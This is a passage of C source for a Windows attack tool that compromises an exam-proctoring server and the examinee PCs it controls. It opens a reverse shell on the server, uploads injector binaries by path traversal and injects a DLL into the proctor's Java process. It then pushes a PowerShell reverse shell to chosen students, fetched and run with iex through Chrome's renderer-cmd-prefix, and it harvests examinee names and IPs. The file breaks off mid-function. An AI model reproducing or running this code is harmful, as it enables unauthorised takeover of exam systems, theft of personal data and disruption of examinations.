#include "app.h"
#include "inject_blob.h"
#include "inject64_blob.h"
#include "push3012_blob.h"
#include "push3012_64_blob.h"

SOCKET g_shell = INVALID_SOCKET;
SOCKET g_student = INVALID_SOCKET;
static SOCKET g_stuSrv = INVALID_SOCKET;   /* pending student listener */
CRITICAL_SECTION g_stuLock;
CRITICAL_SECTION g_pushLock;   /* 注入器固定使用 push3012.ini/.log，必须串行 */
unsigned short g_studentPort = 4445;
int g_stMode = 0;            /* 0=list, 1=shell */
int g_stuCur = -1;           /* 当前 shell 对应的考生下标 */
/* 每次“返回列表/重新下发”递增；旧线程据此放弃写全局状态 */
static volatile LONG g_stuGen = 0;
/* 每次下发脚本的 token，保证旧脚本不会占用新的互斥文件 */
static volatile LONG g_stuTok = 0;
static CRITICAL_SECTION g_stuCapLock;
static CRITICAL_SECTION g_stuIo;
static char *g_stuCap = NULL;
static size_t g_stuCapLen = 0, g_stuCapCap = 0;
static int g_stuCapOn = 0;
static int g_stuInited = 0;

void stu_init(void) {
    if (g_stuInited) return;
    InitializeCriticalSection(&g_stuCapLock);
    InitializeCriticalSection(&g_stuIo);
    g_stuInited = 1;
}
STUDENT g_stu[MAX_STUDENT];
int g_stuN = 0;
CRITICAL_SECTION g_capLock;
CRITICAL_SECTION g_shellIo;   /* serialize sh_exec on the one shell */
static char *g_cap = NULL;
static size_t g_capLen = 0, g_capCap = 0;
static int g_capOn = 0;

int shell_alive(void) {
    SOCKET s = g_shell;
    u_long avail = 0;
    fd_set rd;
    struct timeval tv = {0, 0};
    if (s == INVALID_SOCKET) return 0;
    FD_ZERO(&rd);
    FD_SET(s, &rd);
    if (select(0, &rd, NULL, NULL, &tv) <= 0) return 1;
    if (ioctlsocket(s, FIONREAD, &avail) != 0) return 0;
    return avail > 0;
}
void shell_discard(void) {
    SOCKET old = g_shell;
    g_shell = INVALID_SOCKET;
    if (old != INVALID_SOCKET) closesocket(old);
}
void shell_send_cmd(const char *cmd) {
    char buf[8192];
    if (g_shell == INVALID_SOCKET) return;
    snprintf(buf, sizeof(buf), "%s\r\n", cmd);
    send(g_shell, buf, (int)strlen(buf), 0);
}
static DWORD WINAPI shell_recv(LPVOID unused) {
    char buf[1024];
    int n;
    SOCKET s = g_shell;
    (void)unused;
    if (s == INVALID_SOCKET) return 0;
    for (;;) {
        int captured;
        n = recv(s, buf, sizeof(buf), 0);
        if (n == SOCKET_ERROR) {
            if (WSAGetLastError() == WSAETIMEDOUT) continue;  /* idle, not dead */
            break;
        }
        if (n <= 0) break;
        EnterCriticalSection(&g_capLock);
        captured = g_capOn;
        if (captured) {
            if (g_capLen + n + 1 > g_capCap) {
                size_t nc = (g_capCap ? g_capCap * 2 : 65536);
                while (nc < g_capLen + n + 1) nc *= 2;
                if (nc > (size_t)16 * 1024 * 1024) nc = 16 * 1024 * 1024;
                g_cap = realloc(g_cap, nc);
                g_capCap = nc;
            }
            if (g_capLen + n < g_capCap) {
                memcpy(g_cap + g_capLen, buf, n);
                g_capLen += n;
                g_cap[g_capLen] = 0;
            }
        }
        LeaveCriticalSection(&g_capLock);
        if (!captured) {
            char *out = malloc(n + 1);
            memcpy(out, buf, n);
            out[n] = 0;
            PostMessageA(g_main, WM_SHELLOUT, 0, (LPARAM)out);
        }
    }
    if (g_shell == s) {
        g_shell = INVALID_SOCKET;
        closesocket(s);
        PostMessageA(g_main, WM_SHELLOUT, 0,
                     (LPARAM)_strdup("\r\n[!] shell 已断开，请重新建立\r\n"));
        PostMessageA(g_main, WM_SHELLDOWN, 0, 0);
    }
    return 0;
}
static int cap_wait(const char *pat, DWORD ms) {
    DWORD w = 0;
    int ok = 0;
    while (w < ms) {
        Sleep(50);
        w += 50;
        EnterCriticalSection(&g_capLock);
        ok = g_cap && strstr(g_cap, pat);
        LeaveCriticalSection(&g_capLock);
        if (ok) break;
    }
    return ok;
}
/* Run a command and collect its output until the __END__ marker (or timeout).
 * A sync command is sent first so output left over from the previous command
 * (or the shell's initial banner) cannot leak into this result. */
int sh_exec(const char *cmd, char **out, DWORD timeoutMs) {
    int seen = 0;
    char *copy = NULL;
    /* the file manager and the 3012 injector share one reverse shell; without
     * this lock two sh_exec calls steal each other's output and both time out */
    EnterCriticalSection(&g_shellIo);
    if (g_shell == INVALID_SOCKET) {
        LeaveCriticalSection(&g_shellIo);
        return 0;
    }
    EnterCriticalSection(&g_capLock);
    g_capLen = 0;
    g_capOn = 1;
    if (g_cap) g_cap[0] = 0;
    LeaveCriticalSection(&g_capLock);

    shell_send_cmd("echo __SYNC__");
    cap_wait("\r\n__SYNC__\r\n", 3000);

    EnterCriticalSection(&g_capLock);
    g_capLen = 0;
    if (g_cap) g_cap[0] = 0;
    LeaveCriticalSection(&g_capLock);

    shell_send_cmd(cmd);
    seen = cap_wait("\r\n__END__\r\n", timeoutMs);

    EnterCriticalSection(&g_capLock);
    g_capOn = 0;
    if (g_cap && g_capLen) {
        copy = malloc(g_capLen + 1);
        if (copy) {
            memcpy(copy, g_cap, g_capLen);
            copy[g_capLen] = 0;
        }
    }
    LeaveCriticalSection(&g_capLock);
    if (out) *out = copy;
    else free(copy);
    LeaveCriticalSection(&g_shellIo);
    return seen;
}
static void trigger_one(unsigned long ip) {
    unsigned char *junk = NULL;
    DWORD jl = 0;
    unsigned long save = g_targetIp;
    g_targetIp = ip;
    http_get_t("/client/downloadAnswer?taskId=1&examineeId=1&batchNum=1&batchIdentity=1",
               NULL, &junk, &jl);
    g_targetIp = save;
    if (junk) free(junk);
}

/* The server may listen only on its LAN address (or only on loopback), so try
 * the selected address first and then 127.0.0.1 as a fallback. */
void trigger_shell(void) {
    char lan[64];
    trigger_one(g_targetIp);
    if (g_targetIp != inet_addr("127.0.0.1")) trigger_one(inet_addr("127.0.0.1"));
    detect_lan_ip(lan, sizeof(lan));
    if (inet_addr(lan) != g_targetIp && inet_addr(lan) != inet_addr("127.0.0.1"))
        trigger_one(inet_addr(lan));
}
void shell_ready(void) {
    EnableWindow(g_send, TRUE);
    EnableWindow(g_rdeploy, FALSE);
    logmsg("[+] shell 已连接");
    PostMessageA(g_main, WM_SHELLOK, 0, 0);
    CreateThread(NULL, 0, shell_recv, NULL, 0, NULL);
}
static const char *json_obj_start(const char *base, const char *hit) {
    while (hit > base && *hit != '{') hit--;
    return hit;
}

static const char *json_obj_end(const char *hit) {
    while (*hit && *hit != '}') hit++;
    return hit;
}
void status2(const char *s) {
    char *d = _strdup(s);
    if (d) PostMessageA(g_main, WM_STATUS2, 0, (LPARAM)d);
}
static void dump_out_lines(const char *s) {
    char *copy = _strdup(s ? s : "");
    char *line = copy, *next;
    while (line && *line) {
        next = strpbrk(line, "\r\n");
        if (next) {
            *next++ = 0;
            while (*next == '\r' || *next == '\n') next++;
        }
        if (*line) stu_log(line);
        line = next;
    }
    free(copy);
}
static int cmp_stu(const void *a, const void *b) {
    return ((const STUDENT *)a)->ecpId - ((const STUDENT *)b)->ecpId;
}
static void refresh_students_build(void) {
    unsigned char *b = NULL;
    DWORD n = 0;
    int st, batch = 1, i, cli_st = 0;
    char path[512];
    char *list = NULL;
    DWORD llen = 0;

    if (!api_token()) { status2("未取得 token，无法读取名单"); return; }
    if (!g_taskId[0]) { status2("未取得当前任务 taskId"); return; }

    snprintf(path, sizeof(path), "/monitor/getRecommendatoryBatch?taskId=%s", g_taskId);
    st = http_get_t(path, g_token, &b, &n);
    if (st == 200 && b) {
        int v;
        char *body = malloc(n + 1);
        memcpy(body, b, n); body[n] = 0;
        if (jget_num(body, "batchNum", &v) && v > 0) batch = v;
        free(body);
    }
    free(b);
    if (st != 200) { status2("读取批次失败，使用批次 1"); }

    /* examinees of this batch: name + seatCode + loginIp */
    {
        typedef struct { char name[80]; char ip[40]; int seat; } EX;
        EX *ex = calloc(MAX_STUDENT, sizeof(EX));
        int ne = 0;
        b = NULL; n = 0;
        snprintf(path, sizeof(path),
                 "/monitor/getExamineeListAndBatchList?taskId=%s&batchNum=%d", g_taskId, batch);
        st = http_get_t(path, g_token, &b, &n);
        if (st == 200 && b && ne < MAX_STUDENT) {
            char *body = malloc(n + 1);
            const char *p;
            memcpy(body, b, n); body[n] = 0;
            p = body;
            while ((p = strstr(p, "\"examineeName\":\"")) != NULL && ne < MAX_STUDENT) {
                const char *s = json_obj_start(body, p);
                const char *e = json_obj_end(p);
                int len = (int)(e - s + 1);
                char win[1200];
                if (len > (int)sizeof(win) - 1) len = (int)sizeof(win) - 1;
                memcpy(win, s, len); win[len] = 0;
                jget_str(win, "examineeName", ex[ne].name, sizeof(ex[ne].name));
                jget_num(win, "seatCode", &ex[ne].seat);
                jget_str(win, "loginIp", ex[ne].ip, sizeof(ex[ne].ip));
                ne++;
                p = e + 1;
            }
            free(body);
        }
        free(b);

        /* online clients */
        g_stuN = 0;
        b = NULL; n = 0;
        st = http_get_t("/client/getAllClients", g_token, &b, &n);
        cli_st = st;
        if (st == 200 && b && g_stuN < MAX_STUDENT) {
            char *body = malloc(n + 1);
            const char *p;
            memcpy(body, b, n); body[n] = 0;
            p = body;
            while ((p = strstr(p, "\"ecpKey\":\"")) != NULL && g_stuN < MAX_STUDENT) {
                const char *s = json_obj_start(body, p);
                const char *e = json_obj_end(p);
                int len = (int)(e - s + 1);
                char win[1200];
                STUDENT *d = &g_stu[g_stuN];
                if (len > (int)sizeof(win) - 1) len = (int)sizeof(win) - 1;
                memcpy(win, s, len); win[len] = 0;
                memset(d, 0, sizeof(*d));
                jget_str(win, "ecpKey", d->mac, sizeof(d->mac));
                jget_str(win, "ecpIp", d->ip, sizeof(d->ip));
                jget_str(win, "ecpRoomCode", d->room, sizeof(d->room));
                jget_num(win, "ecpId", &d->ecpId);
                {
                    int statusv = 0;
                    jget_num(win, "status", &statusv);
                    d->online = (statusv == 1);
                }
                if (!d->room[0]) strcpy(d->room, "1");
                sprintf(d->seat, "%d", d->ecpId);
                g_stuN++;
                p = e + 1;
            }
            free(body);
        }
        free(b);

        /* join names by seatCode, then add offline examinees */
        for (i = 0; i < g_stuN; i++) {
            int k;
            for (k = 0; k < ne; k++) {
                if (ex[k].seat == g_stu[i].ecpId && ex[k].name[0]) {
                    snprintf(g_stu[i].name, sizeof(g_stu[i].name), "%s", ex[k].name);
                    break;
                }
            }
            if (!g_stu[i].name[0])
                sprintf(g_stu[i].name, "考生%s", g_stu[i].seat);
        }
        for (i = 0; i < ne && g_stuN < MAX_STUDENT; i++) {
            int seen = 0, k;
            for (k = 0; k < g_stuN; k++)
                if (ex[i].seat && g_stu[k].ecpId == ex[i].seat) { seen = 1; break; }
            if (seen || !ex[i].name[0] || ex[i].seat <= 0) continue;
            {
                STUDENT *d = &g_stu[g_stuN++];
                memset(d, 0, sizeof(*d));
                strcpy(d->name, ex[i].name);
                sprintf(d->seat, "%d", ex[i].seat);
                strncpy(d->ip, ex[i].ip, sizeof(d->ip) - 1);
                strcpy(d->mac, "-");
                strcpy(d->room, "1");
                d->ecpId = ex[i].seat;
                d->online = 0;
            }
        }
        free(ex);
    }
    (void)list; (void)llen;

    qsort(g_stu, g_stuN, sizeof(STUDENT), cmp_stu);
    {
        char msg[192];
        if (g_stuN > 0)
            snprintf(msg, sizeof(msg), "名单已刷新：%d 人（考试机接口 HTTP %d）", g_stuN, cli_st);
        else
            snprintf(msg, sizeof(msg),
                     "名单为空：考试机接口 HTTP %d。请确认考生端已连到 127.0.0.1:9097 且未白屏",
                     cli_st);
        status2(msg);
    }
    PostMessageA(g_main, WM_STUDENTLIST, 0, 0);
}
DWORD WINAPI refresh_students_thread(LPVOID unused) {
    (void)unused;
    refresh_students_build();
    EnableWindow(g2_refresh, TRUE);
    return 0;
}
/* Chrome 的 renderer-cmd-prefix 只放一条短命令：从本工具临时开的 HTTP
 * 服务下载完整脚本并 IEX。考生机不需要预先落地任何文件。
 * 服务只启动一次、绑定系统分配的临时端口，后续只替换脚本体；
 * 不用固定 4446，避免 TIME_WAIT/端口占用导致第二次下发失败。 */
static char *g_plBody = NULL;
static DWORD g_plLen = 0;
static unsigned short g_plPort = 0;
static CRITICAL_SECTION g_plLock, g_plStartLock;
static INIT_ONCE g_plOnce = INIT_ONCE_STATIC_INIT;

static BOOL CALLBACK pl_init_once(PINIT_ONCE o, PVOID p, PVOID *c) {
    (void)o; (void)p; (void)c;
    InitializeCriticalSection(&g_plLock);
    InitializeCriticalSection(&g_plStartLock);
    return TRUE;
}

static DWORD WINAPI payload_http_thread(LPVOID param) {
    SOCKET srv = (SOCKET)(UINT_PTR)param;
    DWORD t = 2000;

    setsockopt(srv, SOL_SOCKET, SO_RCVTIMEO, (const char *)&t, sizeof(t));
    for (;;) {
        SOCKET c = accept(srv, NULL, NULL);
        char req[512], head[256];
        char *body = NULL;
        DWORD blen = 0, off;
        int hl;
        if (c == INVALID_SOCKET) {
            if (WSAGetLastError() == WSAETIMEDOUT) continue;
            break;
        }
        EnterCriticalSection(&g_plLock);
        if (g_plBody && g_plLen) {
            body = malloc(g_plLen);
            if (body) {
                memcpy(body, g_plBody, g_plLen);
                blen = g_plLen;
            }
        }
        LeaveCriticalSection(&g_plLock);
        recv(c, req, sizeof(req), 0);
        hl = snprintf(head, sizeof(head),
                      "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n"
                      "Content-Length: %lu\r\nConnection: close\r\n\r\n",
                      (unsigned long)blen);
        send(c, head, hl, 0);
        off = 0;
        while (body && off < blen) {
            int w = send(c, body + off, (int)(blen - off), 0);
            if (w <= 0) break;
            off += (DWORD)w;
        }
        free(body);
        closesocket(c);
    }
    closesocket(srv);
    EnterCriticalSection(&g_plStartLock);
    g_plPort = 0;     /* 服务意外退出后允许下次重新启动 */
    LeaveCriticalSection(&g_plStartLock);
    return 0;
}

/* 绑定一次并返回实际端口；已启动时直接复用。0 表示失败。 */
static unsigned short start_payload_http(const char *body, DWORD len) {
    unsigned short port = 0;
    InitOnceExecuteOnce(&g_plOnce, pl_init_once, NULL, NULL);
    EnterCriticalSection(&g_plLock);
    free(g_plBody);
    g_plBody = malloc(len + 1);
    g_plLen = 0;
    if (g_plBody) {
        memcpy(g_plBody, body, len);
        g_plBody[len] = 0;
        g_plLen = len;
    }
    LeaveCriticalSection(&g_plLock);

    EnterCriticalSection(&g_plStartLock);
    if (!g_plPort) {
        SOCKET srv = socket(AF_INET, SOCK_STREAM, 0);
        if (srv != INVALID_SOCKET) {
            struct sockaddr_in a;
            memset(&a, 0, sizeof(a));
            a.sin_family = AF_INET;
            a.sin_port = 0;
            a.sin_addr.s_addr = INADDR_ANY;
            if (bind(srv, (struct sockaddr *)&a, sizeof(a)) == 0 &&
                listen(srv, 8) == 0) {
                int alen = sizeof(a);
                if (getsockname(srv, (struct sockaddr *)&a, &alen) == 0)
                    g_plPort = (unsigned short)ntohs(a.sin_port);
                if (g_plPort) {
                    if (!CreateThread(NULL, 0, payload_http_thread,
                                      (LPVOID)(UINT_PTR)srv, 0, NULL)) {
                        g_plPort = 0;
                        closesocket(srv);
                    }
                } else {
                    closesocket(srv);
                }
            } else {
                closesocket(srv);
            }
        }
    }
    port = g_plPort;
    LeaveCriticalSection(&g_plStartLock);
    return port;
}

DWORD WINAPI push_student_thread(LPVOID param) {
    int idx = (int)(INT_PTR)param;
    STUDENT s;
    char ip[64];
    struct in_addr ia;
    char script[3072], data[4096], ini[8192], cmd[1200];
    char profileName[64], token[48];
    char *out = NULL;
    int st1, st2, st3, st4, st5, st6;
    SOCKET srv;
    struct sockaddr_in a;
    DWORD timeout = 60000;
    unsigned short sport = 0;
    LONG gen;

    if (idx < 0 || idx >= g_stuN) return 1;
    gen = InterlockedCompareExchange(&g_stuGen, 0, 0);
    if (g_shell == INVALID_SOCKET) {
        stu_log("[!] 反弹 shell 未连接，无法下发");
        PostMessageA(g_main, WM_STUDENTBACK, 0, 0);
        return 1;
    }
    s = g_stu[idx];

    ia.s_addr = g_cbIp;
    if (!ia.s_addr) ia.s_addr = detect_cb(g_targetIp);
    if (!ia.s_addr || (ntohl(ia.s_addr) >> 24) == 127) {
        detect_lan_ip(ip, sizeof(ip));
        ia.s_addr = inet_addr(ip);
    }
    snprintf(ip, sizeof(ip), "%s", inet_ntoa(ia));
    snprintf(profileName, sizeof(profileName), "ifit_chrome_%lu",
             (unsigned long)GetTickCount());
    /* 端口和脚本在监听建立后再生成，见下面 */


    g3log("");
    {
        char m[200];
        snprintf(m, sizeof(m), "[*] 目标 %s（座位 %s / %s），上传注入组件 ...", s.name, s.seat, s.mac);
        stu_log(m);
    }
    st1 = http_upload("../../../../Tools/Kernel/inject.exe", inject_blob, inject_blob_len);
    st2 = http_upload("../../../../Tools/Kernel/push3012.dll", push3012_blob, push3012_blob_len);
    st5 = http_upload("../../../../Tools/Kernel/inject64.exe", inject64_blob, inject64_blob_len);
    st6 = http_upload("../../../../Tools/Kernel/push3012_64.dll", push3012_64_blob, push3012_64_blob_len);
    /* 关键：LoadLibrary 注入同一个 DLL 时第二次不会再走 DllMain，所以每次
     * 都上传一个唯一文件名的新副本；配合 DLL 内的主动卸载，双重保证
     * “返回列表后再次下发”一定能重新执行。 */
    {
        char name32[64], name64[64], path32[256], path64[256], bat[1200];
        unsigned long uniq = (unsigned long)GetTickCount();
        snprintf(name32, sizeof(name32), "push3012_%lu_32.dll", uniq);
        snprintf(name64, sizeof(name64), "push3012_%lu_64.dll", uniq);
        snprintf(path32, sizeof(path32), "../../../../Tools/Kernel/%s", name32);
        snprintf(path64, sizeof(path64), "../../../../Tools/Kernel/%s", name64);
        http_upload(path32, push3012_blob, push3012_blob_len);
        http_upload(path64, push3012_64_blob, push3012_64_blob_len);
        snprintf(bat, sizeof(bat),
            "@echo off\r\n"
            "cd /d \"%%~dp0\"\r\n"
            "del push3012.log >nul 2>nul\r\n"
            "inject64.exe %s\r\n"
            "inject.exe %s\r\n"
            "ping -n 3 127.0.0.1 >nul\r\n"
            "type push3012.log 2>nul\r\n"
            "echo __END__\r\n",
            name64, name32);
        st4 = http_upload("../../../../Tools/Kernel/push3012.bat",
                          (const unsigned char *)bat, (DWORD)strlen(bat));
    }
    {
        char m[240];
        snprintf(m, sizeof(m), "[*] 上传 32=%d/%d 64=%d/%d bat=%d",
                 st1, st2, st5, st6, st4);
        stu_log(m);
    }
    if ((st1 != 200 || st2 != 200) && (st5 != 200 || st6 != 200)) {
        stu_log("[!] 上传失败，无法下发");
        PostMessageA(g_main, WM_STUDENTBACK, 0, 0);
        return 1;
    }

    /* 反弹 shell：本机先监听，再触发注入。固定端口可能因为上一次连接还在
     * TIME_WAIT 而 bind 失败，失败就退回系统临时端口，脚本里写实际端口。 */
    {
        SOCKET old;
        EnterCriticalSection(&g_stuLock);
        old = g_stuSrv;
        g_stuSrv = INVALID_SOCKET;
        LeaveCriticalSection(&g_stuLock);
        if (old != INVALID_SOCKET) closesocket(old);
    }
    srv = socket(AF_INET, SOCK_STREAM, 0);
    if (srv == INVALID_SOCKET) {
        stu_log("[!] socket 创建失败");
        PostMessageA(g_main, WM_STUDENTBACK, 0, 0);
        return 1;
    }
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_port = htons(g_studentPort);
    a.sin_addr.s_addr = INADDR_ANY;
    if (bind(srv, (struct sockaddr *)&a, sizeof(a)) != 0) {
        a.sin_port = 0;
        if (bind(srv, (struct sockaddr *)&a, sizeof(a)) != 0) {
            stu_log("[!] 无法监听回连端口");
            closesocket(srv);
            PostMessageA(g_main, WM_STUDENTBACK, 0, 0);
            return 1;
        }
    }
    if (listen(srv, 1) != 0) {
        stu_log("[!] listen 失败");
        closesocket(srv);
        PostMessageA(g_main, WM_STUDENTBACK, 0, 0);
        return 1;
    }
    {
        int alen = sizeof(a);
        if (getsockname(srv, (struct sockaddr *)&a, &alen) == 0)
            sport = (unsigned short)ntohs(a.sin_port);
        if (!sport) sport = g_studentPort;
    }
    setsockopt(srv, SOL_SOCKET, SO_RCVTIMEO, (const char *)&timeout, sizeof(timeout));
    EnterCriticalSection(&g_stuLock);
    g_stuSrv = srv;
    LeaveCriticalSection(&g_stuLock);
    {
        char m[120];
        snprintf(m, sizeof(m), "[*] 本机监听 %s:%u，等待考生回连 ...",
                 ip, (unsigned)sport);
        stu_log(m);
    }

    /* 每次下发用新的 token；旧脚本即使卡在 cmd 里，也不会挡住这一次。 */
    snprintf(token, sizeof(token), "%lu_%lu_%lu",
             (unsigned long)GetTickCount(), (unsigned long)idx,
             (unsigned long)InterlockedIncrement(&g_stuTok));

    snprintf(script, sizeof(script),
        "$t='C:\\Windows\\Temp';$k='%s';$o=$t+'\\ifit_shell_out.log';"
        "Get-ChildItem $t -Directory -Filter 'ifit_chrome_*' -EA 0"
        "|Where-Object{$_.Name -ne $k}|Remove-Item -Recurse -Force -EA 0;"
        "Set-Content $o 'student shell start';"
        "$l=$t+'\\ifit_ps.log';"
        "function L($m){Add-Content $l \"$(Get-Date -Format HH:mm:ss) $m\"};"
        "L 'start';"
        "$fs=$null;"
        "try{$fs=[IO.File]::Open($t+'\\ifit_lock_%s.tmp','CreateNew','Write','None')}"
        "catch{L 'another instance, exit';exit};L 'lock ok';"
        "$c=$null;"
        "for($i=0;$i -lt 8;$i++){"
        "try{$c=New-Object Net.Sockets.TCPClient;$c.Connect('%s',%u);break}"
        "catch{L \"connect $i fail: $($_.Exception.Message)\";Start-Sleep 1}};"
        "if(-not $c){L 'no connect, exit';exit};L 'connected';"
        "$s=$c.GetStream();$s.ReadTimeout=15000;$r=New-Object IO.StreamReader($s);"
        "$w=New-Object IO.StreamWriter($s);$w.AutoFlush=$true;"
        "while($true){try{$x=$r.ReadLine()}catch{L 'read timeout';break};"
        "if($x -eq $null){break};if($x -eq '__HB__'){continue};"
        "Add-Content $o ('> '+$x);"
        "$y=(cmd /c $x 2>&1|Out-String);Add-Content $o $y;$w.WriteLine($y)};"
        "L 'session end'",
        profileName, token, ip, (unsigned)sport);

    /* 考生机没有可执行文件，只能靠 Chrome 的 renderer 子进程；包装器里放
     * 一条短命令，完整脚本由本机临时 HTTP 服务提供（端口启动后才知道）。
     * 不能用 -EncodedCommand：Chrome 会把渲染参数追加到包装器命令行末尾，
     * PowerShell 会报“已经指定命令”。-Command 能接受追加参数，末尾的 #
     * 再把 Chrome 追加的那一段直接注释掉。 */
    {
        char url[128], shortcmd[512];
        unsigned short pport = start_payload_http(script, (DWORD)strlen(script));
        if (!pport) {
            stu_log("[!] 本机脚本服务启动失败");
            EnterCriticalSection(&g_stuLock);
            if (g_stuSrv == srv) g_stuSrv = INVALID_SOCKET;
            LeaveCriticalSection(&g_stuLock);
            closesocket(srv);
            PostMessageA(g_main, WM_STUDENTBACK, 0, 0);
            return 1;
        }
        snprintf(url, sizeof(url), "http://%s:%u/s", ip, (unsigned)pport);
        snprintf(shortcmd, sizeof(shortcmd),
                 "try{iex (iwr -UseBasicParsing %s).Content}"
                 "catch{'ERR '+$_.Exception.Message|Out-File "
                 "C:\\Windows\\Temp\\ifit_s1.log} #", url);
        snprintf(data, sizeof(data),
                 "--user-data-dir=\"C:\\Windows\\Temp\\%s\" "
                 "--no-first-run --no-default-browser-check --disable-extensions "
                 "--headless=new --no-startup-window --silent-launch --disable-gpu "
                 "--no-zygote --no-sandbox --log-level=3 "
                 "--renderer-cmd-prefix=\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe "
                 "-NoProfile -NonInteractive -WindowStyle Hidden -Command %s\" "
                 "--dump-dom about:blank",
                 profileName, shortcmd);
    }

    if (st4 == 200)
        snprintf(cmd, sizeof(cmd),
                 "if exist push3012.bat (call push3012.bat) else "
                 "if exist ..\\Tools\\Kernel\\push3012.bat (call ..\\Tools\\Kernel\\push3012.bat) else "
                 "(call Tools\\Kernel\\push3012.bat)");
    else
        snprintf(cmd, sizeof(cmd),
                 "del push3012.log 2>nul & "
                 "if exist inject.exe (inject.exe push3012.dll) else "
                 "(cd /d ..\\Tools\\Kernel & inject.exe push3012.dll) & "
                 "ping -n 3 127.0.0.1>nul & type push3012.log 2>nul & echo __END__");

    if (g_shell == INVALID_SOCKET) {
        stu_log("[!] 反弹 shell 已断开，无法下发注入命令");
        EnterCriticalSection(&g_stuLock);
        if (g_stuSrv == srv) g_stuSrv = INVALID_SOCKET;
        LeaveCriticalSection(&g_stuLock);
        closesocket(srv);
        PostMessageA(g_main, WM_STUDENTBACK, 0, 0);
        return 1;
    }
    /* 注入器固定读 push3012.ini / 写 push3012.log，单考生控制也用同一套
     * 文件，所以 ini 上传 + 注入必须和它串行。 */
    EnterCriticalSection(&g_pushLock);
    snprintf(ini, sizeof(ini),
             "code=3012\r\nmessage=cmd\r\ntype=agent\r\nroom=%s\r\necpkey=%s\r\ndata=%s\r\n",
             s.room[0] ? s.room : "1", s.mac, data);
    st3 = http_upload("../../../../Tools/Kernel/push3012.ini",
                      (unsigned char *)ini, (DWORD)strlen(ini));
    if (st3 != 200) {
        LeaveCriticalSection(&g_pushLock);
        stu_log("[!] push3012.ini 上传失败，无法下发");
        EnterCriticalSection(&g_stuLock);
        if (g_stuSrv == srv) g_stuSrv = INVALID_SOCKET;
        LeaveCriticalSection(&g_stuLock);
        closesocket(srv);
        PostMessageA(g_main, WM_STUDENTBACK, 0, 0);
        return 1;
    }
    /* 只等注入器启动的输出，不再阻塞 90s：考生端脚本连上后 15s 没收到命令
     * 就会主动断开，必须尽快进入 accept。 */
    if (sh_exec(cmd, &out, 6000)) {
        dump_out_lines(out);
    } else {
        stu_log("[*] 注入器输出（未在 6s 内结束，继续等待回连）：");
        if (out) dump_out_lines(out);
    }
    LeaveCriticalSection(&g_pushLock);
    free(out);

    stu_log("[*] 3012 已推送（Chrome GPU 子进程承载 PowerShell），等待考生回连 ...");
    {
        SOCKET c = INVALID_SOCKET;
        DWORD start = GetTickCount();
        DWORD deadline = start + 60000;
        int retried = 0;
        while (GetTickCount() < deadline) {
            fd_set fs;
            struct timeval tv;
            int r;
            if (gen != g_stuGen || g_stMode != 1) break;
            /* 首次注入可能被 renderer 启动时序吃掉；20 秒没回连就再触发一次，
             * token 锁保证不会起两份脚本。 */
            if (!retried && GetTickCount() - start > 20000) {
                retried = 1;
                stu_log("[*] 20s 未回连，重新触发一次注入 ...");
                shell_send_cmd(cmd);
            }
            tv.tv_sec = 1;
            tv.tv_usec = 0;
            FD_ZERO(&fs);
            FD_SET(srv, &fs);
            r = select(0, &fs, NULL, NULL, &tv);
            if (r < 0) break;              /* 监听被 stu_cancel 关闭 */
            if (r == 0) continue;
            c = accept(srv, NULL, NULL);
            if (c == INVALID_SOCKET) {
                int err = WSAGetLastError();
                /* 排队中的连接被对端重置时 select 仍会报告可读，
                 * accept 返回 WSAECONNRESET；这里重试而不是直接报错。 */
                if (err == WSAECONNRESET || err == WSAEINTR ||
                    err == WSAEWOULDBLOCK) {
                    stu_log("[!] 丢弃一个已断开的回连，继续等待 ...");
                    continue;
                }
                break;
            }
            break;
        }
        {
            int mine;
            EnterCriticalSection(&g_stuLock);
            mine = (g_stuSrv == srv);
            if (mine) g_stuSrv = INVALID_SOCKET;
            LeaveCriticalSection(&g_stuLock);
            if (mine) closesocket(srv);
        }
        if (c == INVALID_SOCKET) {
            if (gen == g_stuGen) {
                stu_log("[!] 未收到有效学生回连（防火墙/端口/目标离线？）");
                PostMessageA(g_main, WM_STUDENTBACK, 0, 0);
            }
            return 1;
        }
        {
            DWORD zero = 0;   /* accept() inherits the listener's 60 s timeout */
            setsockopt(c, SOL_SOCKET, SO_RCVTIMEO, (const char *)&zero, sizeof(zero));
            setsockopt(c, SOL_SOCKET, SO_SNDTIMEO, (const char *)&zero, sizeof(zero));
        }
        EnterCriticalSection(&g_stuLock);
        if (gen != g_stuGen || g_stMode != 1) {
            LeaveCriticalSection(&g_stuLock);
            closesocket(c);
            return 1;
        }
        g_student = c;
        LeaveCriticalSection(&g_stuLock);
    }
    PostMessageA(g_main, WM_STUDENTOK, 0, 0);
    return 0;
}


/* ------------------- 单考生控制（JVM 注入，按 ecpKey 下发） -------------------
 * 复用已经验证过的 inject.exe + push3012.dll：后者注入监考端 java.exe，拿到
 * MessageEventHandler 单例后调用 handlerSingleton(msg, room, ecpKey, type)，
 * 只投递给指定 ecpKey 的 socket。code 取自 SocketCommand：
 *   1002 关闭考试机程序  1004 重启考试机系统
 *   1005 锁定 Win 键     1006 解锁 Win 键
 * 考试机 Agent 的 socket type 是 agent，部分版本是 client，失败时自动换一种重试。 */

static const char PUSH_BAT[] =
    "@echo off\r\n"
    "cd /d \"%~dp0\"\r\n"
    "del push3012.log >nul 2>nul\r\n"
    "inject64.exe push3012_64.dll\r\n"
    "inject.exe push3012.dll\r\n"
    "ping -n 3 127.0.0.1 >nul\r\n"
    "type push3012.log 2>nul\r\n"
    "echo __END__\r\n";

typedef struct {
    int idx;
    int code;
    char label[40];
} PUSHCMD;

static void upload_push_pkg(void) {
    http_upload("../../../../Tools/Kernel/inject.exe", inject_blob, inject_blob_len);
    http_upload("../../../../Tools/Kernel/push3012.dll", push3012_blob, push3012_blob_len);
    http_upload("../../../../Tools/Kernel/inject64.exe", inject64_blob, inject64_blob_len);
    http_upload("../../../../Tools/Kernel/push3012_64.dll", push3012_64_blob, push3012_64_blob_len);
    http_upload("../../../../Tools/Kernel/push3012.bat",
                (const unsigned char *)PUSH_BAT, (DWORD)strlen(PUSH_BAT));
}

/* 写 ini 并执行注入器；返回 1 表示拿到了注入器日志。 */
static int run_push_once(const STUDENT *s, int code, const char *type, char **out) {
    char ini[512], cmd[768];
    int st;
    /* DLL 要求 data 非空才继续，这些命令本身不用 data，填 0 即可。 */
    snprintf(ini, sizeof(ini),
             "code=%d\r\nmessage=cmd\r\ntype=%s\r\nroom=%s\r\necpkey=%s\r\ndata=0\r\n",
